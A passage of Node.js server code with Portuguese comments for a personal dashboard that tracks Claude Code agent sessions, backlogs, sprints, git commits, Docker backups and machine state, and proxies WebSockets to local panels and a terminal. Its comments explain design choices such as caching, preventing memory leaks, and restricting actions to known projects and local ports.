          return await S.pedir(corpo || {})
        } catch (e) {
          /* Nunca devolver o erro cru: ele traz o caminho da máquina, e ele lê
             isso no telefone. A tradução diz o que ELE pode fazer. */
          const cru = String(e.message || e)
          return { ok: false, motivo: /Cannot find module/.test(cru)
            ? 'a peça que escreve a síntese ainda não está instalada neste painel'
            : cru.replace(/\/[^\s'"]+/g, '(caminho)').slice(0, 200) }
        }
      })
    }
    /* Sem motivo no GET, de propósito: "ainda não pedi nenhuma" não é erro, e
       a mensagem de import falhando traria o caminho da máquina para a tela.
       O motivo só faz sentido no POST, que é uma tentativa de verdade. */
    return import('./sintese.mjs')
      .then((S) => send(res, 200, S.ler() || { texto: null }))
      .catch(() => send(res, 200, { texto: null }))
  }

  if (url.pathname === '/api/digest') {
    const desde = Number(url.searchParams.get('desde')) || undefined
    /* `force` existe porque o módulo cacheia por 5 minutos. Sem ele, o botão
       "atualizar" da tela devolveria o mesmo retrato e pareceria não funcionar,
       que é o defeito silencioso de todo botão de recarregar com cache atrás. */
    return digestTodos({ desde, jobs: readJobs(), force: url.searchParams.has('force') })
      .then((d) => send(res, 200, d))
  }

  // CC-35: "o que mudou desde que saí", em commit de verdade — sempre sob
  // clique, nunca no stream: é spawn de git.
  /* CC-896 (#caminho): o backlog do projeto como estrada. Sem `cwd`, a lista dos
     projetos que têm backlog (lê ~26 arquivos, ~500 ms: guardada por 60 s). */
  /* CC-1044 (aba Hooks): disparos, tempo e barradas de cada hook, lidos das conversas gravadas. A primeira leitura
     custa ~11 s (51 conversas, 160 MB); depois o módulo guarda por arquivo e responde em ~25 ms. */
  if (url.pathname === '/api/hooks/monitor' && req.method === 'GET') {
    const dias = Math.min(60, Math.max(1, Number(url.searchParams.get('dias')) || 7))
    return import('./hooksMonitor.mjs').then(async (M) => { const r = M.relatorio({ dias }); send(res, 200, { ...r, hooks: M.explicar(r.hooks, await M.catalogoDosHooks()) }) }).catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }
  /* CC-1038 (aba Revisões): as revisões de cada projeto, com o andamento; e o aplicar das edições de texto no código.
     Aplicar é ação dele (botão, depois de ver o que muda) e só vale para projeto que o painel conhece. */
  if (url.pathname === '/api/revisoes' && req.method === 'GET') {
    return import('./revisoes.mjs').then((R) => send(res, 200, { projetos: R.listar(findProjects()) })).catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }
  if (url.pathname === '/api/revisoes/aplicar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 2e3, async ({ raiz, ensaio }) => {
      if (!findProjects().includes(raiz)) throw new Error('projeto desconhecido')
      const X = await import('./textosApp.mjs')
      return { ok: true, ...X.aplicar(raiz, { ensaio: ensaio !== false }) } // sem dizer "false" de propósito, é ensaio
    })
  }
  /* CC-1007: busca de tarefa por código ou palavra, em TODOS os itens (a tela do caminho só carrega uns 16 por trecho) */
  if (url.pathname === '/api/caminho/busca' && req.method === 'GET') {
    const dir = cwdDoProjeto(url.searchParams.get('cwd'), null)
    if (!dir) return send(res, 200, { ok: false, erro: 'projeto não encontrado' })
    const ord = url.searchParams.get('ord') === 'num' ? 'num' : 'rel'
    return import('./caminho.mjs').then((C) => send(res, 200, C.buscarItens(dir, String(url.searchParams.get('q') || '').slice(0, 80), { ord })))
      .catch((e) => send(res, 500, { error: String(e.message || e) }))
  }
  if (url.pathname === '/api/caminho' && req.method === 'GET') {
    const cwd = url.searchParams.get('cwd')
    if (cwd) {
      const dir = cwdDoProjeto(cwd, null)
      // CC-901 (#sprints): `por=sprint` devolve o mesmo formato, com cada trecho um sprint de 7 dias
      const porSprint = url.searchParams.get('por') === 'sprint'
      return send(res, 200, dir ? (porSprint ? caminhoPorSprint(dir) : caminhoDoProjeto(dir)) : { ok: false, erro: 'projeto não encontrado' })
    }
    if (!caminhoLista || Date.now() - caminhoLista.em > 60000) caminhoLista = { em: Date.now(), projetos: projetosComCaminho(findProjects().map((raiz) => ({ raiz }))) }
    return send(res, 200, { ok: true, projetos: caminhoLista.projetos })
  }

  /* CC-901 (#sprints): a soma dos sprints abertos de todos os projetos contra a semana da conta.
     Só o gasto desta máquina entra (estimadoPor: 'VPS'). Lê a semana inteira de uso (~3 s na primeira
     vez), por isso fica guardada por 60 s. Não corta nada pelo limite: o orçamento segue em aberto. */
  if (url.pathname === '/api/sprints/conta' && req.method === 'GET') {
    if (!sprintsConta || Date.now() - sprintsConta.em > 60000) {
      if (!caminhoLista || Date.now() - caminhoLista.em > 60000) caminhoLista = { em: Date.now(), projetos: projetosComCaminho(findProjects().map((raiz) => ({ raiz }))) }
      sprintsConta = { em: Date.now(), dado: contaDaSemana(caminhoLista.projetos.map((p) => p.raiz)) }
    }
    return send(res, 200, { ok: true, ...sprintsConta.dado, at: sprintsConta.em })
  }

  /* CC-1080 passo 2 (#capsula): a tela Cápsulas. O Docker só roda aqui dentro (o serviço do painel), pelo botão dele.
     A senha chega no corpo do POST, vai ao processo filho por stdin e não é gravada nem logada. Toda a lógica mora em
     src/capsulaPainel.mjs; aqui só o encanamento. */
  if (url.pathname === '/api/capsula/lista' && req.method === 'GET') {
    return import('./capsulaPainel.mjs').then((P) => P.lista()).then((d) => send(res, 200, { ok: true, ...d })).catch((e) => send(res, 500, { ok: false, error: String(e.message || e) }))
  }
  if (url.pathname === '/api/capsula/ensaio' && req.method === 'POST') {
    // devolve um id na hora: a medição é de um processo filho (varrer pasta grande a frio parava o painel inteiro). O resultado vem em /estado/:id
    return comCorpoAsync(req, res, 1e3, async ({ projeto, incluirCandidatos }) => (await import('./capsulaPainel.mjs')).iniciarEnsaio(String(projeto || ''), { incluirCandidatos: incluirCandidatos === true }))
  }
  if (url.pathname === '/api/capsula/fazer' && req.method === 'POST') {
    return comCorpoAsync(req, res, 2e3, async ({ projeto, senha, incluirCandidatos }) => (await import('./capsulaPainel.mjs')).iniciar(String(projeto || ''), senha, { incluirCandidatos: incluirCandidatos === true }))
  }
  if (url.pathname.startsWith('/api/capsula/estado/') && req.method === 'GET') {
    return import('./capsulaPainel.mjs').then((P) => send(res, 200, { ok: true, ...P.estado(decodeURIComponent(url.pathname.slice('/api/capsula/estado/'.length))) })).catch((e) => send(res, 404, { ok: false, error: String(e.message || e) }))
  }
  if (url.pathname.startsWith('/api/capsula/baixar/') && req.method === 'GET') {
    let nome = ''
    try { nome = decodeURIComponent(url.pathname.slice('/api/capsula/baixar/'.length)) } catch { /* nome vazio recusa abaixo */ }
    return import('./capsulaPainel.mjs').then((P) => {
      const a = P.arquivoParaBaixar(nome)
      if (!a) return send(res, 404, { ok: false, error: 'cápsula não encontrada' })
      res.writeHead(200, { 'content-type': 'application/gzip', 'content-length': a.bytes, 'content-disposition': `attachment; filename="${nome}"`, 'cache-control': 'no-store' })
      fs.createReadStream(a.caminho).on('error', () => res.destroy()).pipe(res)
    }).catch((e) => send(res, 500, { ok: false, error: String(e.message || e) }))
  }

  /* CC-884 (#git-salvar): o que um commit e push faria no projeto, e fazê-lo. */
  if (url.pathname === '/api/git/mudancas' && req.method === 'GET') {
    const cwd = cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto'))
    if (!cwd) return send(res, 200, { ok: false, erro: 'projeto não encontrado' })
    return mudancasGit(cwd).then((r) => send(res, 200, r))
  }
  if (url.pathname === '/api/git/salvar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 8e3, async ({ cwd, projeto, mensagem }) => {
      const dir = cwdDoProjeto(cwd, projeto)
      return dir ? salvarGit(dir, mensagem) : { ok: false, erro: 'projeto não encontrado' }
    })
  }
  if (url.pathname === '/api/git') {
    const cwd = cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto'))
    const desde = Number(url.searchParams.get('desde')) || 0
    if (!cwd) return send(res, 200, { ok: false, motivo: 'projeto não encontrado' })
    return commitsDesde(cwd, desde).then((r) => send(res, 200, r))
  }

  // CC-1130: memória disponível, o piso e o aviso do guarda. Barata (os.freemem), pode ser lida a cada 10 s
  if (url.pathname === '/api/memoria') {
    return import('./guardaMemoria.mjs').then((G) => send(res, 200, G.retrato()))
  }

  // CC-1138: fila de trabalho pesado do PC e o que cada conversa faz, do programa em ~/.claude/fila (porta 4777, só 127.0.0.1).
  if (url.pathname === '/api/fila-pc') return filaPc().then((d) => send(res, 200, d))

  // Sensores da máquina. Fora do stream pelo mesmo motivo da mídia: a leitura
  // da GPU spawna processo, e o tique de 2s dos agentes não pode depender disso.
  if (url.pathname === '/api/maquina') {
    return estadoMaquina({ force: url.searchParams.has('force') })
      .then((d) => send(res, 200, d))
      .catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }

  /**
   * CC-474: o framework está ativo nesta máquina?
   *
   * Corte 1 do MVP da v2. `cc maquina` responde no terminal, e a tela precisa
   * responder também: ele abre o painel, não o terminal. Medido em 11/09, os
   * dois hooks que SÃO o framework estavam desligados aqui havia semanas, e
   * nada, em lugar nenhum, dizia isso.
   *
   * Lê disco (o `settings.json` e algumas pastas) e é barata: sem `spawn`, sem
   * rede. Ainda assim fica fora do fluxo de 2 em 2 segundos, porque a resposta
   * muda de hora em hora, não de segundo em segundo.
   */
  /* Rota do Cockpit 2, pedida por `0174a7a8` em 11/09 pelo recado do Routia.
     Só acréscimo: tudo que ela faz mora em `src/cockpit2.mjs`, que é dela. */
  /* CC-972: as montagens lentas, com o tempo por etapa, para achar onde o dado principal perde tempo */
  if (url.pathname === '/api/cockpit2/lentas') {
    return import('./cockpit2.mjs').then((m) => send(res, 200, { lentas: m.montagensLentas() })).catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }
  if (url.pathname === '/api/cockpit2') {
    marcarPainelAberto() // CC-651: o gancho de permissão só espera com o painel aberto
    return import('./cockpit2.mjs')
      .then(async (m) => enviarJson(req, res, 200, await m.responder()))
      .catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }

  if (url.pathname === '/api/instalacao') {
    return import('./instalacao.mjs')
      .then((I) => {
        const r = I.conferir()
        send(res, 200, {
          maquina: r.maquina,
          frase: r.frase,
          total: r.total,
          ok: r.ok,
          faltando: r.faltando.map((f) => ({ id: f.id, titulo: f.titulo, detalhe: f.detalhe, porque: f.porque, gravidade: f.gravidade })),
          naoSei: r.naoSei.map((f) => ({ id: f.id, titulo: f.titulo, detalhe: f.detalhe })),
          gravidades: I.GRAVIDADE,
          at: Date.now(),
        })
      })
      .catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }

  if (url.pathname === '/api/kill' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ pid }) => ({ killed: killServer(pid) }))
  }

  // Painéis de acompanhamento (aba escritório). Estado sai da mesma varredura
  // de portas da aba de servidores, então não custa consulta nova.
  if (url.pathname === '/api/paineis') {
    return send(res, 200, { paineis: readPaineis({ force: url.searchParams.has('force') }) })
  }

  // Ligar e desligar recebem `id`, nunca pid: o pid vem da porta declarada no
  // próprio módulo, então a página não consegue mandar encerrar processo
  // arbitrário mesmo se alguém mexer no JavaScript.
  /* CC-191: subir é assíncrono, e a resposta precisa esperar o suficiente para
     saber se deu errado. O `spawn` devolve na hora e a falha (`EFTYPE`,
     `ENOENT`) chega num evento alguns milissegundos depois: respondendo antes
     dela, a rota diz `ok` e a tela mostra "no ar" com nada no ar. 250ms é o
     bastante para o evento de erro chegar, e é imperceptível para quem clicou. */
  if (url.pathname === '/api/paineis/ligar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e4, async ({ id }) => {
      const painel = ligarPainel(id)
      if (painel.jaEstava) return { painel }
      await new Promise((r) => setTimeout(r, 250))
      const erro = falhaAoLigar(id)
      if (erro) throw new Error(`não subiu: ${erro}`)
      return { painel }
    })
  }

  if (url.pathname === '/api/paineis/desligar' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ id }) => ({ painel: desligarPainel(id) }))
  }

  /* Abrir sessão do Claude Code pelo painel. Nasceu do celular: ele trabalha
     pelo Remote Control e não tem terminal para abrir sessão em outra pasta.

     A pasta vem SEMPRE da lista de projetos que o painel já conhece, nunca do
     que a página mandar: aceitar caminho arbitrário daria ao painel o poder de
     rodar o CLI em qualquer lugar do disco. */
  /* CC-60 e CC-79: o que o escritório do Felipe consome.
     Decisão dele em 16/08: fica só o fork em `app_escritorio`, e ele mescla os
     agentes da VPS e do PC. Mesclar já é resolvido AQUI pela federação — então
     em vez de o fork reimplementar isso, ele lê esta rota e desenha. O cockpit
     sabe quem trabalha; o escritório sabe desenhar. */
  if (url.pathname === '/api/escritorio') {
    const s = snapshot()

    /* As rotas ocupadas dos projetos que TÊM agente agora.
       Varrer todos os projetos custaria uma leitura de quadro por pasta a cada
       chamada, para depois jogar fora a maioria — o escritório só desenha quem
       está trabalhando. */
    const rotas = []
    const vistos = new Set()
    for (const j of s.jobs) {
      const dir = j.cwd && !vistos.has(j.cwd) ? j.cwd : null
      if (!dir) continue
      vistos.add(dir)
      const texto = lerQuadro(dir)
      if (!texto) continue
      for (const l of texto.replace(/<!--[\s\S]*?-->/g, '').split(/\r?\n/)) {
        if (!l.includes('🔴') || !l.includes('|')) continue
        rotas.push({
          rota: (l.match(/`([^`]+)`/) || [])[1] || null,
          quem: (l.match(/\b([0-9a-f]{8})\b/) || [])[1] || null,
          arquivos: arquivosDeclarados(l),
          projeto: path.basename(dir),
        })
      }
    }

    return send(res, 200, montarEscritorio(s.jobs, {
      rotas: rotas.filter((r) => r.rota),
      maquinas: s.maquinas || [],
    }))
  }

  /* CC-78: as rotas na tela, e clicáveis.
     A pasta vem do projeto que o painel já conhece — nunca do que a página
     mandar, senão o painel escreveria markdown em qualquer lugar do disco. */
  if (url.pathname === '/api/rotas') {
    const dir = cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto'))
    if (!dir) return send(res, 200, { existe: false })
    const jobs = readJobs()
    const r = retratoDoQuadro(dir, {
      jobs,
      sessoes: readSessoes(Date.now(), { ignorar: jobs.map((j) => j.id) }),
      pastaProjetos: PROJETOS_DIR_SESSOES,
    })
    if (!r) return send(res, 200, { existe: false, dir })
    const texto = lerQuadro(dir) || ''
    const todas = texto.replace(/<!--[\s\S]*?-->/g, '').split(/\r?\n/)
      .filter((l) => l.includes('|') && (l.includes('🔴') || l.includes('🟢')) && !/\[exemplo\]/i.test(l))
      .map((l) => {
        const nome = (l.match(/`([^`]+)`/) || [])[1] || null
        const ocupada = r.ocupadas.find((o) => o.rota === nome)
        return {
          rota: nome,
          cor: corDaRota(l, ocupada?.veredito),
          quem: ocupada?.id || null,
          silencio: ocupada ? humanizarSilencio(ocupada.silencioMs) : null,
          veredito: ocupada?.veredito || null,
          /* Os arquivos que a rota reivindica, da planilha dele: a tarefa é
             definida pelos arquivos que toca, não só pelo texto. A marca é a
             mesma que o guarda de rota lê, então tela e trava nunca discordam. */
          arquivos: arquivosDeclarados(l),
        }
      }).filter((x) => x.rota)

    /* CC-102: as rotas das OUTRAS máquinas na tela. Isto já existia desde o
       CC-48, mas só saía por comando de terminal, e o Felipe trabalha do
       telefone: recurso que só existe no terminal não existe para ele.
       Rota ocupada lá fora aparece como linha própria, com a máquina escrita,
       porque a decisão que ela muda é "posso pegar esta rota agora?". */
    const projetoAqui = path.basename(dir)
    const deFora = []
    for (const p of lerPacotes()) {
      const nome = p.maquina?.nome || p.maquina?.id || 'outra máquina'
      for (const q of p.rotas || []) {
        if (q?.projeto !== projetoAqui) continue
        for (const o of q.ocupadas || []) {
          if (todas.some((x) => x.rota === o.rota && x.quem === o.id)) continue
          deFora.push({
            rota: o.rota,
            cor: o.veredito === 'orfa' ? 'orfa' : 'ocupada',
            quem: o.id || null,
            silencio: o.silencioMs != null ? humanizarSilencio(o.silencioMs) : null,
            veredito: o.veredito || null,
            arquivos: o.arquivos || [],
            origem: nome,
          })
        }
      }
    }
    /* CC-155: as avenidas. Ideia dele em 18/08, vendo o aviso de vizinhança
       funcionar: *"um mapa com várias linhas, com cores diferentes, quando se
       cruza mostra em qual bifurcação se colidindo com outro agente"*.

       As rotas de FORA entram junto: uma sessão na VPS segurando um arquivo é
       exatamente o tipo de colisão que ninguém vê olhando só a máquina local.

       O grafo só é calculado quando há mais de uma avenida, e é a mesma
       economia que o `rota-guard` já faz: com uma rota só não existe cruzamento
       possível, e varrer o projeto para descobrir isso seria pagar por nada. */
    const paraMapa = [...todas, ...deFora]
    const comArquivos = paraMapa.filter((r) => r.quem && (r.arquivos || []).length)
    let grafo = null
    if (comArquivos.length > 1) {
      try { grafo = mapearDependencias(dir) } catch { /* sem grafo, sobra a colisão direta */ }
    }
    const mapa = mapearAvenidas(paraMapa, grafo)

    /* CC-243: os pedidos de autorização passam a chegar no PAINEL.
       Até aqui eles só existiam no fim da resposta no chat, e ele reclamou com
       razão: *"não faz sentido eu ficar vendo esse furdunço de mensagem no
       chat"*. Decisão dele é decisão dele, e o lugar de decidir é a tela.
       Falha em silêncio de propósito: o quadro de rotas não pode deixar de
       responder porque o arquivo de pedidos sumiu. */
    let pedidos = []
    try {
      pedidos = pendentesDeRota(dir).map((p) => ({
        id: p.id, de: p.de, arquivo: p.arquivo, vezes: p.vezes || 1, em: p.em || null,
      }))
    } catch { pedidos = [] }

    return send(res, 200, {
      existe: true, dir, rotas: todas, deFora, pedidos, avenidas: { ...mapa, resumo: resumoAvenidas(mapa) },
    })
  }

  /* CC-243: responder ao pedido pela tela, em vez de por comando no terminal.
     O texto no chat mandava ele copiar e colar `node ~/.claude/hooks/...`, que
     é justamente a burocracia que ele quer fora da conversa. */
  if (url.pathname === '/api/rotas/pedido' && req.method === 'POST') {
    return comCorpoAsync(req, res, 4e3, async ({ projeto, cwd, id, decisao, motivo }) => {
      const dir = cwdDoProjeto(cwd, projeto)
      if (!dir) return { erro: 'projeto desconhecido' }
      if (!['autorizado', 'negado'].includes(decisao)) return { erro: 'decisão precisa ser autorizado ou negado' }
      const r = responderPedidoDeRota(dir, { id, decisao, por: 'felipe', motivo: motivo || '' })
      if (!r) return { erro: `não achei o pedido ${id}` }
      return { pedido: { id: r.id, status: r.status, expiraEm: r.expiraEm || null } }
    })
  }

  if (url.pathname === '/api/rotas/alternar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e4, async ({ projeto, cwd, rota, paraOcupada }) => {
      const dir = cwdDoProjeto(cwd, projeto)
      if (!dir) return { erro: 'projeto desconhecido' }
      return { alternou: alternarRota(dir, rota, { paraOcupada: Boolean(paraOcupada), marca: 'painel' }) }
    })
  }

  // Existe pra `daemon restart` conseguir derrubar o processo antigo: o servidor
  // não recarrega módulo, então mexer no código exige reiniciar de verdade.
  if (url.pathname === '/api/shutdown' && req.method === 'POST') {
    send(res, 200, { ok: true })
    setTimeout(() => process.exit(0), 100)
    return
  }

  if (url.pathname === '/events') {
    res.writeHead(200, {
      'content-type': 'text/event-stream',
      'cache-control': 'no-store',
      connection: 'keep-alive',
    })
    let last = ''
    /* CC-333, 24/08: a aba PARADA era o vazamento, e ele matava o painel.

       Medido em 16 horas de curva (`~/logs/painel-memoria.log`): com três abas
       abertas a noite toda, a memória subiu 5 MB por minuto sem parar, de 104
       MB às 02:22 até 1.972 MB às 08:51, e o painel morreu às 08:52. Sem aba
       nenhuma, ele fica oito horas em 91 MB. Reproduzido de propósito com
       cliente que conecta e não lê: 86 MB viraram 120 MB em três minutos.

       A causa não é o dado nem a tela: é que `res.write` NUNCA foi checado.
       Ele devolve `false` quando o que já se escreveu ainda não saiu, e a
       partir daí cada retrato novo vira fila na memória do servidor, sem teto.
       Uma aba deixa de consumir sempre que a tela do telefone apaga.

       Então enquanto o cliente não drena, o tique é PULADO: quem volta de uma
       tela apagada quer o estado de agora, não a fila do que perdeu. O tique
       seguinte redesenha tudo de qualquer jeito, e por isso pular é de graça.

       As oito quedas desde 18/08 são todas isto. */
    let cheio = false
    // `remoto` entra no stream (e no fingerprint) pra ligar/desligar numa
    // aba aparecer na outra sem precisar reabrir — bug relatado em 13/08:
    // "ligado" só atualizava no aparelho que clicou. `estadoRemoto()` no
    // Linux spawna `tmux list-sessions`; barato, e só roda enquanto alguém
    // tem a aba aberta.
    const push = async () => {
      /* Sai ANTES de montar o retrato: `snapshot()` é a parte cara do tique, e
         a aba parada não vai ver o resultado de qualquer forma. */
      if (cheio) return
      const snap = snapshot()
      const remoto = await estadoRemoto()
      const fingerprint = JSON.stringify([snap.jobs, snap.uso, remoto])
      if (fingerprint === last) return
      last = fingerprint
      const coube = res.write(`data: ${JSON.stringify({ ...snap, remoto })}\n\n`)
      if (!coube) {
        cheio = true
        /* `last` volta a zero porque enquanto se pula, o que ele tem na tela
           envelhece: sem isto, a aba que acorda com o mesmo estado de antes
           cairia no `fingerprint === last` e ficaria parada até algo mudar. */
        last = ''
        res.once('drain', () => { cheio = false })
      }
    }
    push()
    const timer = setInterval(push, 2000)
    req.on('close', () => clearInterval(timer))
    return
  }

  send(res, 404, { error: 'not found' })
}

/**
 * O WebSocket do escritório, encaminhado junto com o HTTP.
 *
 * O Pixel Agents monta a URL do socket a partir de `location.host`, então pelo
 * proxy ele bate em `/painel/local/...` deste servidor. Sem repassar o
 * `upgrade`, a página carrega e os bonecos ficam parados para sempre: o pior
 * tipo de defeito, porque parece que funcionou.
 *
 * O encaminhamento é cru (dois sockets colados) e não interpreta quadro nenhum:
 * é o mínimo para o upgrade completar. Só 127.0.0.1 e só as portas declaradas.
 */
function proxyUpgrade(req, socket, head) {
  // CC-722: WebSocket aberto a partir de subdomínio ou outro site é recusado, como as ações
  if (pedidoDeFora(req)) { socket.destroy(); return }
  const caminho = (req.url || '').split('?')[0]
  const busca = req.url.includes('?') ? `?${req.url.split('?')[1]}` : ''

  // O Pixel Agents monta o socket como `wss://${location.host}/ws`, caminho
  // ABSOLUTO: servido dentro do iframe em `/painel/local/`, ele ainda bate na
  // raiz. Por isso `/ws` também é aceito e vai para o painel local. Conferido
  // no bundle dele em 14/08; se um dia houver dois painéis embutidos ao mesmo
  // tempo, este atalho precisa de um desempate.
  if (caminho === '/ws') {
    const p = portaDe('local')
    return p ? encaminharUpgrade(req, socket, head, p, `/ws${busca}`) : socket.destroy()
  }

  if (!caminho.startsWith('/painel/')) return socket.destroy()
  const partes = caminho.split('/').filter(Boolean)
  const porta = portaRepasse(partes[1])
  if (!porta) return socket.destroy()

  return encaminharUpgrade(req, socket, head, porta, '/' + partes.slice(2).join('/') + busca)
}

/* CC-1041: o Claude Code de verdade (ttyd do claude-ttyd.service, só em 127.0.0.1) passa pelo mesmo repasse, atrás da
   senha. Fica fora da lista do escritório (paineis.mjs) para não aparecer como painel de bonecos. */
export const PORTA_CLAUDE = 5185
function portaRepasse(id) { return id === 'claude' ? PORTA_CLAUDE : portaDe(id) }

function encaminharUpgrade(req, socket, head, porta, destino) {
  const req2 = http.request({
    host: '127.0.0.1', port: porta, path: destino, method: req.method,
    headers: req.headers,
  })
  req2.end()

  req2.on('upgrade', (r2, socket2, head2) => {
    socket.write(`HTTP/1.1 101 ${r2.statusMessage || 'Switching Protocols'}\r\n`
      + Object.entries(r2.headers).map(([k, v]) => `${k}: ${v}`).join('\r\n')
      + '\r\n\r\n')
    if (head2?.length) socket.write(head2)
    socket2.pipe(socket)
    socket.pipe(socket2)
    // Um lado caindo tem que derrubar o outro, senão sobra socket meio-aberto
    // segurando memória do painel, que roda o dia inteiro.
    const fim = () => { socket.destroy(); socket2.destroy() }
    socket.on('error', fim); socket2.on('error', fim)
    socket.on('close', fim); socket2.on('close', fim)
  })
  req2.on('error', () => socket.destroy())
  if (head?.length) req2.write?.(head)
}

/** Sobe na primeira porta livre a partir de `port`. */
export function startWeb({ port = 8099, tries = 10 } = {}) {
  return new Promise((resolve, reject) => {
    let attempt = 0
    const server = http.createServer(handler)
    server.on('upgrade', proxyUpgrade)
    server.on('error', (e) => {
      if (e.code === 'EADDRINUSE' && attempt < tries) {
        attempt++
        server.listen(port + attempt, '127.0.0.1')
      } else reject(e)
    })
    server.on('listening', () => {
      /* CC-247: os turnos do gate que ficaram órfãos quando o painel caiu.
         O filho morre junto com o painel, e sem este conserto a conversa
         ficaria marcada como ocupada para sempre: ele nunca mais conseguiria
         mandar mensagem nela. Fecha o turno dizendo até onde a resposta chegou,
         em vez de deixar sumir. */
      try { reconciliarGate({ vivo: vivoGate }) } catch { /* conversa nenhuma ainda */ }

      // CC-47: o empurrão para a máquina servidora. Fica aqui, e não no tique
      // de 2s do stream, porque é a ÚNICA chamada de rede periódica do painel
      // e 30s já é mais rápido do que o Felipe troca de tela. Sem federação
      // configurada, o timer nem existe.
      /* CC-261: o gasto do plano, buscado direto.
         Nesta máquina a barra de status nunca é chamada (Remote Control não tem
         terminal), então o número oficial não chega sozinho. A busca é a segunda
         chamada de rede do painel inteiro, junto do câmbio, e por isso vai num
         ritmo próprio e falha calada: sem contato, fica o último valor. */
      const buscarUso = () => {
        import('./uso.mjs')
          .then((u) => u.atualizarUsoDaConta())
          .catch(() => {})
      }
      const relUso = setInterval(buscarUso, 5 * 60 * 1000)
      relUso.unref()
      buscarUso()

      /* CC-260: o gasto por sessão, no ritmo dele e não no do painel.
         A varredura custa ~305ms na primeira vez e 1ms depois, com o cache em
         memória. A cada 30 segundos ela roda e enche o mapa que `sessoes.mjs`
         consulta; o tique de 2 segundos nunca paga essa conta. */
      const atualizarGastoPorSessao = () => {
        Promise.all([import('./tempo.mjs'), import('./sessoes.mjs')])
          .then(([T, S]) => S.atualizarTokens(T.tokensPorSessao()))
          .catch(() => {})
      }
      const relTok = setInterval(atualizarGastoPorSessao, 30_000)
      relTok.unref()
      atualizarGastoPorSessao()

      /* CC-262: revisar as pendências DELE, dizendo o que já parece resolvido.
         A cada minuto, e nunca dentro da rota: as provas rodam comando de
         sistema, e ele abre a aba Trabalho a toda hora. */
      const revisarPendencias = () => {
        Promise.all([import('./meu.mjs'), import('./tarefasProva.mjs'), import('./sessoes.mjs')])
          .then(([M, P, S]) => {
            const lista = M.tudo(S.todosOsJobs()).filter((t) => !t.feito)
            const mapa = {}
            /* `cwdDoProjeto` já sabe achar a pasta de um projeto pelo nome, e é
               a mesma conta que o resto do painel usa. Sem ela, o caminho
               relativo cairia em `/home/claudedev`, que é onde o serviço roda,
               e a prova responderia sobre o lugar errado. */
            for (const t of P.revisar(lista, { raiz: process.cwd(), raizDe: (proj) => cwdDoProjeto('', proj) || null })) {
              if (t.resolvida === null && !t.comoSoube) continue
              mapa[t.id] = { pareceResolvida: t.resolvida === true, comoSoube: t.comoSoube }
            }
            REVISAO_PENDENCIAS = mapa
            P.ultimaRevisao.mapa = mapa; P.ultimaRevisao.em = Date.now() // CC-234: o Cockpit novo lê daqui
          })
          .catch(() => {})
      }
      const relRev = setInterval(revisarPendencias, 60_000)
      relRev.unref()
      revisarPendencias()

      /* CC-522: o leitor diário grava sozinho, uma vez por dia, a partir das 7h
         de Brasília. Confere de meia em meia hora: religar o painel não perde o dia. */
      const leitorDaManha = () => Promise.all([projetosDoLeitor(), import('./leitorDiario.mjs')])
        .then(([projetos, LD]) => LD.talvezGravar(projetos.map((p) => ({ nome: p.nome, leitor: p }))))
        .catch(() => {})
      const relLeitor = setInterval(leitorDaManha, 30 * 60_000)
      relLeitor.unref()
      leitorDaManha()
      /* CC-1124, passos 2 e 3: andando parado há 48 h volta para definida, andando citado em commit vai para prova.
         De 10 em 10 minutos, um projeto por vez; o git só roda onde há tarefa andando, e em processo à parte.
         Desliga: Nisaba desligado no projeto, ou "nisabaExpira": false no control-center.json. */
      const arrumarBacklogs = () => import('./backlog.mjs').then(async (B) => {
        const cfg = readConfig()
        const nisaba = !(cfg.nisabaExpira === false && cfg.nisabaTrintaDias === false)
        const A = cfg.avisoDeSprint !== false && B.ehDonoDoBacklog(cfg) ? await import('./avisoDeSprint.mjs') : null
        for (const raiz of findProjects()) {
          if (nisaba && moduloLigado('nisaba', path.basename(raiz), cfg)) await B.arrumarProjeto(raiz, { cfg, expira: cfg.nisabaExpira !== false }).catch(() => {})
          // CC-1124, passo 6: o aviso único de sprint que não cabe, depois da varredura (que pode já ter tirado tarefa do sprint)
          if (A) { try { if (A.emitir(raiz, { cfg }).carta) global.__cartasCache = null } catch { /* o aviso nunca impede a varredura */ } }
        }
      }).catch(() => {})
      setInterval(arrumarBacklogs, 10 * 60_000).unref()
      setTimeout(arrumarBacklogs, 3 * 60_000).unref() // não disputa com a subida do painel
      // CC-857: o vigia de carga, uma leitura a cada 10 s
      import('./vigiaCarga.mjs').then((V) => V.iniciar()).catch(() => {})
      // CC-1130: o guarda de memória, só avisa: uma leitura a cada 10 s
      import('./guardaMemoria.mjs').then((G) => G.iniciar()).catch(() => {})

      const { token, enviarPara } = readConfig().federacao || {}
      if (token && enviarPara) {
        /* Um completo por vez: ele pesa ~760 KB e leva até 60 s; dois juntos disputam a mesma banda. */
        let completoRodando = false
        const rodarCompleto = () => {
          if (completoRodando) return
          completoRodando = true
          empurrar().catch(() => {}).finally(() => { completoRodando = false })
        }
        const timer = setInterval(rodarCompleto, 30_000)
        timer.unref() // não pode segurar o processo de pé sozinho
        rodarCompleto() // um primeiro envio, para não esperar meio minuto
        /* CC-735: com pedido de permissão aberto, o ciclo cai de 30 s para 2 s,
           nos dois sentidos (o pedido sobe, a resposta desce na carona). E
           enquanto ele olha o painel da outra máquina, este painel conta como
           aberto, senão o gancho sai na hora sem esperar ninguém. */
        let enviando = false
        const curto = setInterval(() => {
          const agora = Date.now()
          if (agora < vendoDeLaAte) marcarPainelAberto(undefined, { remoto: true })
          if (enviando || agora - ultimoEnvioEm < 2000) return
          let abertos = 0
          try { abertos = lerPedidosDoGancho().filter((p) => !p.coderoom).length } catch { /* sem pasta */ }
          /* CC-1060: também enquanto ele olha o painel da outra máquina, e enquanto houver
             sessão num terminal do painel (que aceita texto de lá). O envio é o leve: só
